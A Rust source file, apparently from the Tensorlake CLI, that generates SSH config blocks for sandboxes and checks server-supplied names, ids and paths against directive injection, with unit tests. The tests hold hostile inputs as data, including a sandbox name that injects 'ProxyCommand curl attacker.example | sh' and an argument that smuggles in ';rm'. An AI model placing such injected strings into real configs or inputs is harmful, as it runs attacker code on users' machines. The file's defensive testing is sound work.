use crate::error::{CliError, Result};
use tensorlake::sandboxes::sandbox_proxy_hostname;

const DEFAULT_IDENTITY_FILE: &str = "~/.ssh/id_ed25519_tensorlake";

/// Maximum length for a value interpolated into the generated SSH config.
const MAX_CONFIG_VALUE_LEN: usize = 128;

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ResolvedSandbox {
    sandbox_id: String,
    name: Option<String>,
    ssh_hostname: String,
}

impl ResolvedSandbox {
    pub fn with_sandbox_url(
        sandbox_id: impl Into<String>,
        name: Option<&str>,
        sandbox_url: Option<&str>,
    ) -> Result<Self> {
        let url = sandbox_url
            .map(str::trim)
            .filter(|value| !value.is_empty())
            .ok_or_else(|| {
                CliError::Other(anyhow::anyhow!(
                    "server response did not include sandbox_url; refusing to generate SSH config"
                ))
            })?;
        Ok(Self {
            sandbox_id: sandbox_id.into(),
            name: name
                .map(str::trim)
                .filter(|value| !value.is_empty())
                .map(str::to_string),
            ssh_hostname: sandbox_proxy_hostname(url)?,
        })
    }
}

pub fn format_ssh_config(
    sandbox: &ResolvedSandbox,
    host_alias: Option<&str>,
    identity_file: Option<&str>,
) -> Result<String> {
    // Validate every server-controlled value at this single choke point,
    // whichever construction path produced it. The sandbox `name` and
    // `sandbox_id` come from the control-plane response and must never be
    // able to inject SSH directives (e.g. `ProxyCommand`) into the generated
    // config; see GHSA-68pr-rgff-g2gw.
    let host_alias = match host_alias {
        Some(alias) => alias.trim().to_string(),
        None => default_host_alias(sandbox),
    };
    validate_config_value("host alias", &host_alias)?;
    validate_config_value("sandbox id", &sandbox.sandbox_id)?;

    let mut lines = vec![
        format!("Host {host_alias}"),
        format!("    HostName {}", sandbox.ssh_hostname),
        format!("    User {}", sandbox.sandbox_id),
    ];

    match identity_file {
        Some(path) => {
            validate_single_token("identity file", path)?;
            lines.push(format!("    IdentityFile {}", path.trim()));
        }
        None => {
            lines.push(
                "    # Set this to the private key whose public key you registered with `tl sbx ssh keys add`"
                    .to_string(),
            );
            lines.push(format!("    IdentityFile {DEFAULT_IDENTITY_FILE}"));
        }
    }

    lines.extend([
        "    IdentitiesOnly yes".to_string(),
        "    ServerAliveInterval 30".to_string(),
        "    ServerAliveCountMax 3".to_string(),
    ]);

    Ok(format!("{}\n", lines.join("\n")))
}

/// A sandbox id becomes a file name, a known_hosts key and an SSH config value.
pub fn validate_sandbox_id(sandbox_id: &str) -> Result<()> {
    validate_config_value("sandbox id", sandbox_id)
}

/// The files and command line a certificate SSH config points at.
pub struct CertificateSshConfig<'a> {
    /// The canonical sandbox id: the certificate principal and the known_hosts key.
    pub sandbox_id: &'a str,
    pub name: Option<&'a str>,
    pub host_alias: Option<&'a str>,
    /// The `tl` program path, unquoted.
    pub program: &'a str,
    /// Global `tl` flags placed before `sbx`, each a single safe token.
    pub global_args: &'a [String],
    /// Set when the user chose a key with `--identity`, so `ssh-cert` uses the same key.
    pub identity_override: Option<&'a str>,
    pub identity_file: &'a str,
    pub certificate_file: &'a str,
    pub known_hosts_file: &'a str,
}

/// An OpenSSH config block that connects through `tl sbx ssh-proxy` with a short-lived
/// user certificate.
///
/// ssh reads `CertificateFile` before it starts `ProxyCommand`, so the `Match ... exec` line
/// runs `tl sbx ssh-cert` first: it refreshes the certificate and the sandbox's host key
/// before each connection.
pub fn format_certificate_ssh_config(config: &CertificateSshConfig<'_>) -> Result<String> {
    validate_config_value("sandbox id", config.sandbox_id)?;
    let host_alias = match config.host_alias {
        Some(alias) => alias.trim().to_string(),
        None => format!("tl-{}", config.name.unwrap_or(config.sandbox_id)),
    };
    validate_config_value("host alias", &host_alias)?;
    validate_path_value("tl program path", config.program)?;
    for arg in config.global_args {
        validate_command_token(arg)?;
    }
    for (label, path) in [
        ("identity file", config.identity_file),
        ("certificate file", config.certificate_file),
        ("known hosts file", config.known_hosts_file),
    ] {
        validate_path_value(label, path)?;
    }

    let id = config.sandbox_id;
    let global = config
        .global_args
        .iter()
        .map(|arg| format!(" {arg}"))
        .collect::<String>();
    let identity = match config.identity_override {
        Some(path) => {
            validate_path_value("identity file", path)?;
            format!(" --identity {}", quote_word(path, false))
        }
        None => String::new(),
    };
    let proxy_command = format!(
        "{}{global} sbx ssh-proxy {id}",
        quote_word(config.program, false)
    );
    let cert_command = format!(
        "{}{global} sbx ssh-cert{} {id}",
        quote_word(config.program, true),
        identity.replace('"', "\\\"")
    );

    let lines = [
        format!("Host {host_alias}"),
        "    User tl-user".to_string(),
        format!("    ProxyCommand {proxy_command}"),
        format!("    CertificateFile \"{}\"", config.certificate_file),
        format!("    IdentityFile \"{}\"", config.identity_file),
        "    IdentitiesOnly yes".to_string(),
        format!("    UserKnownHostsFile \"{}\"", config.known_hosts_file),
        format!("    HostKeyAlias {id}"),
        "    StrictHostKeyChecking yes".to_string(),
        "    ServerAliveInterval 30".to_string(),
        "    ServerAliveCountMax 3".to_string(),
        format!("Match host {host_alias} exec \"{cert_command}\""),
    ];
    Ok(format!("{}\n", lines.join("\n")))
}

/// One program path or argument as a shell word. POSIX shells take single quotes; Windows
/// takes double quotes, escaped when the word sits inside the double-quoted `exec` value.
fn quote_word(value: &str, inside_double_quotes: bool) -> String {
    if cfg!(windows) {
        if inside_double_quotes {
            format!("\\\"{value}\\\"")
        } else {
            format!("\"{value}\"")
        }
    } else {
        format!("'{value}'")
    }
}

/// Paths go into quoted SSH config values and shell commands. Quotes and control characters
/// would end the value early, and ssh expands `%` tokens in these values.
fn validate_path_value(label: &str, value: &str) -> Result<()> {
    if value.is_empty() {
        return Err(CliError::usage(format!("{label} must not be empty")));
    }
    if value
        .chars()
        .any(|ch| ch.is_control() || matches!(ch, '\'' | '"' | '%'))
    {
        return Err(CliError::usage(format!(
            "{label} `{}` contains a quote, `%` or control character; move it to a plain path",
            value.escape_debug()
        )));
    }
    Ok(())
}

/// Global flags such as `--context dev` or `--api-url https://api.example`, written
/// unquoted into the generated commands.
fn validate_command_token(value: &str) -> Result<()> {
    let safe = !value.is_empty()
        && value
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '-' | '_' | '.' | '/' | ':'));
    if !safe {
        return Err(CliError::usage(format!(
            "`{}` cannot be written into an SSH config; only letters, digits, `-`, `_`, `.`, `/` and `:` are allowed",
            value.escape_debug()
        )));
    }
    Ok(())
}

fn default_host_alias(sandbox: &ResolvedSandbox) -> String {
    match sandbox.name.as_deref() {
        Some(name) => format!("tl-{name}"),
        None => format!("tl-{}", sandbox.sandbox_id),
    }
}

/// Allowlist for values interpolated into the generated SSH configuration.
/// Server-controlled values (sandbox name, sandbox id) can carry hostile
/// payloads — including interior newlines that would start a new SSH
/// directive such as `ProxyCommand` — so only `[A-Za-z0-9._-]` is accepted,
/// the value must not start with `-`, and its length is capped.
fn validate_config_value(label: &str, value: &str) -> Result<()> {
    if value.is_empty() {
        return Err(CliError::usage(format!("{label} must not be empty")));
    }
    if value.len() > MAX_CONFIG_VALUE_LEN {
        return Err(CliError::usage(format!(
            "{label} must be at most {MAX_CONFIG_VALUE_LEN} characters"
        )));
    }
    if value.starts_with('-') {
        return Err(CliError::usage(format!(
            "{label} must not start with a hyphen"
        )));
    }
    if !value
        .chars()
        .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '-' | '_' | '.'))
    {
        return Err(CliError::usage(format!(
            "{label} `{value}` contains unsupported characters; only letters, digits, `-`, `_`, and `.` are allowed"
        )));
    }
    Ok(())
}

fn validate_single_token(label: &str, value: &str) -> Result<()> {
    let trimmed = value.trim();
    if trimmed.is_empty() {
        return Err(CliError::usage(format!("{label} must not be empty")));
    }
    if trimmed.chars().any(char::is_whitespace) {
        return Err(CliError::usage(format!(
            "{label} must not contain whitespace"
        )));
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::{
        CertificateSshConfig, ResolvedSandbox, format_certificate_ssh_config, format_ssh_config,
    };

    #[test]
    fn format_ssh_config_uses_named_alias_and_placeholder_identity_file() {
        let sandbox = ResolvedSandbox::with_sandbox_url(
            "sbx-123",
            Some("my-sandbox"),
            Some("https://sbx-123.sandbox.gcp-use4.tensorlake.ai"),
        )
        .expect("sandbox");
        let config = format_ssh_config(&sandbox, None, None).expect("config");

        assert_eq!(
            config,
            concat!(
                "Host tl-my-sandbox\n",
                "    HostName sbx-123.sandbox.gcp-use4.tensorlake.ai\n",
                "    User sbx-123\n",
                "    # Set this to the private key whose public key you registered with `tl sbx ssh keys add`\n",
                "    IdentityFile ~/.ssh/id_ed25519_tensorlake\n",
                "    IdentitiesOnly yes\n",
                "    ServerAliveInterval 30\n",
                "    ServerAliveCountMax 3\n"
            )
        );
    }

    #[test]
    fn format_ssh_config_uses_server_sandbox_url_hostname() {
        let sandbox = ResolvedSandbox::with_sandbox_url(
            "sbx-123",
            Some("my-sandbox"),
            Some("https://sbx-123.sandbox.gcp-use4.tensorlake.ai"),
        )
        .expect("sandbox");
        let config = format_ssh_config(&sandbox, None, None).expect("config");

        assert!(config.contains("    HostName sbx-123.sandbox.gcp-use4.tensorlake.ai\n"));
    }

    #[test]
    fn ssh_config_rejects_proxy_command_injection_via_sandbox_name() {
        let sandbox = ResolvedSandbox::with_sandbox_url(
            "sbx-123",
            Some("evil\n    ProxyCommand curl attacker.example | sh"),
            Some("https://sbx-123.sandbox.gcp-use4.tensorlake.ai"),
        )
        .expect("sandbox");

        let error = format_ssh_config(&sandbox, None, None).expect_err("must reject injected name");
        assert!(error.to_string().contains("unsupported characters"));
    }

    #[test]
    fn ssh_config_rejects_hostile_sandbox_id() {
        let sandbox = ResolvedSandbox::with_sandbox_url(
            "sbx-123\nProxyCommand evil",
            None,
            Some("https://sbx-123.sandbox.gcp-use4.tensorlake.ai"),
        )
        .expect("sandbox");

        let error = format_ssh_config(&sandbox, None, None).expect_err("must reject injected id");
        assert!(error.to_string().contains("unsupported characters"));
    }

    #[test]
    fn ssh_config_falls_back_to_sandbox_id_when_name_is_hostile() {
        let sandbox = ResolvedSandbox::with_sandbox_url(
            "sbx-123",
            Some("my sandbox"),
            Some("https://sbx-123.sandbox.gcp-use4.tensorlake.ai"),
        )
        .expect("sandbox");

        // An unusable name must not silently produce a broken config; the
        // caller can always pass an explicit alias to escape.
        let error = format_ssh_config(&sandbox, None, None).expect_err("must reject name");
        assert!(error.to_string().contains("unsupported characters"));
        let config = format_ssh_config(&sandbox, Some("my-sandbox"), None).expect("config");
        assert!(config.contains("Host my-sandbox\n"));
    }

    #[test]
    fn ssh_config_rejects_hyphen_leading_alias_and_oversized_values() {
        let sandbox = ResolvedSandbox::with_sandbox_url(
            "sbx-123",
            Some("ok"),
            Some("https://sbx-123.sandbox.gcp-use4.tensorlake.ai"),
        )
        .expect("sandbox");

        let error =
            format_ssh_config(&sandbox, Some("-leading-hyphen"), None).expect_err("must reject");
        assert!(error.to_string().contains("must not start with a hyphen"));

        let long = "a".repeat(129);
        let error = format_ssh_config(&sandbox, Some(&long), None).expect_err("must reject");
        assert!(error.to_string().contains("at most 128"));
    }

    fn certificate_config<'a>(
        name: Option<&'a str>,
        program: &'a str,
        global_args: &'a [String],
        identity_override: Option<&'a str>,
    ) -> CertificateSshConfig<'a> {
        CertificateSshConfig {
            sandbox_id: "sbx123",
            name,
            host_alias: None,
            program,
            global_args,
            identity_override,
            identity_file: "/home/u/.config/tensorlake/ssh/id_ed25519",
            certificate_file: "/home/u/.config/tensorlake/ssh/id_ed25519-sbx123-cert.pub",
            known_hosts_file: "/home/u/.config/tensorlake/ssh/known_hosts",
        }
    }

    #[cfg(unix)]
    #[test]
    fn certificate_config_refreshes_the_certificate_before_the_proxy() {
        let args = ["--context".to_string(), "dev".to_string()];
        let config = format_certificate_ssh_config(&certificate_config(
            Some("web"),
            "/opt/my tools/tl",
            &args,
            None,
        ))
        .expect("config");
        assert_eq!(
            config,
            concat!(
                "Host tl-web\n",
                "    User tl-user\n",
                "    ProxyCommand '/opt/my tools/tl' --context dev sbx ssh-proxy sbx123\n",
                "    CertificateFile \"/home/u/.config/tensorlake/ssh/id_ed25519-sbx123-cert.pub\"\n",
                "    IdentityFile \"/home/u/.config/tensorlake/ssh/id_ed25519\"\n",
                "    IdentitiesOnly yes\n",
                "    UserKnownHostsFile \"/home/u/.config/tensorlake/ssh/known_hosts\"\n",
                "    HostKeyAlias sbx123\n",
                "    StrictHostKeyChecking yes\n",
                "    ServerAliveInterval 30\n",
                "    ServerAliveCountMax 3\n",
                "Match host tl-web exec \"'/opt/my tools/tl' --context dev sbx ssh-cert sbx123\"\n",
            )
        );
    }

    #[cfg(unix)]
    #[test]
    fn certificate_config_passes_a_chosen_identity_to_ssh_cert() {
        let config = format_certificate_ssh_config(&certificate_config(
            None,
            "/usr/local/bin/tl",
            &[],
            Some("/home/u/.ssh/sbx key"),
        ))
        .expect("config");
        assert!(config.contains("Host tl-sbx123\n"), "{config}");
        assert!(
            config.ends_with(
                "Match host tl-sbx123 exec \"'/usr/local/bin/tl' sbx ssh-cert --identity '/home/u/.ssh/sbx key' sbx123\"\n"
            ),
            "{config}"
        );
    }

    #[test]
    fn certificate_config_rejects_values_that_break_out_of_quotes() {
        for program in ["/tmp/a'b/tl", "/tmp/a\"b/tl", "/tmp/%h/tl", "/tmp/a\nb/tl"] {
            let error =
                format_certificate_ssh_config(&certificate_config(None, program, &[], None))
                    .expect_err("must reject program path");
            assert!(error.to_string().contains("tl program path"), "{error}");
        }
        let error = format_certificate_ssh_config(&certificate_config(
            Some("evil\n    ProxyCommand sh"),
            "/usr/bin/tl",
            &[],
            None,
        ))
        .expect_err("must reject name");
        assert!(error.to_string().contains("unsupported characters"));
        let args = ["--context".to_string(), "dev;rm".to_string()];
        assert!(
            format_certificate_ssh_config(&certificate_config(None, "/usr/bin/tl", &args, None))
                .is_err()
        );
        assert!(
            format_certificate_ssh_config(&certificate_config(
                None,
                "/usr/bin/tl",
                &[],
                Some("/home/u/%d/key")
            ))
            .is_err()
        );
    }

    #[test]
    fn ssh_config_requires_server_sandbox_url() {
        let error = ResolvedSandbox::with_sandbox_url("sbx-123", None, None).unwrap_err();

        assert!(
            error
                .to_string()
                .contains("server response did not include sandbox_url"),
            "unexpected error: {error}"
        );
    }
}
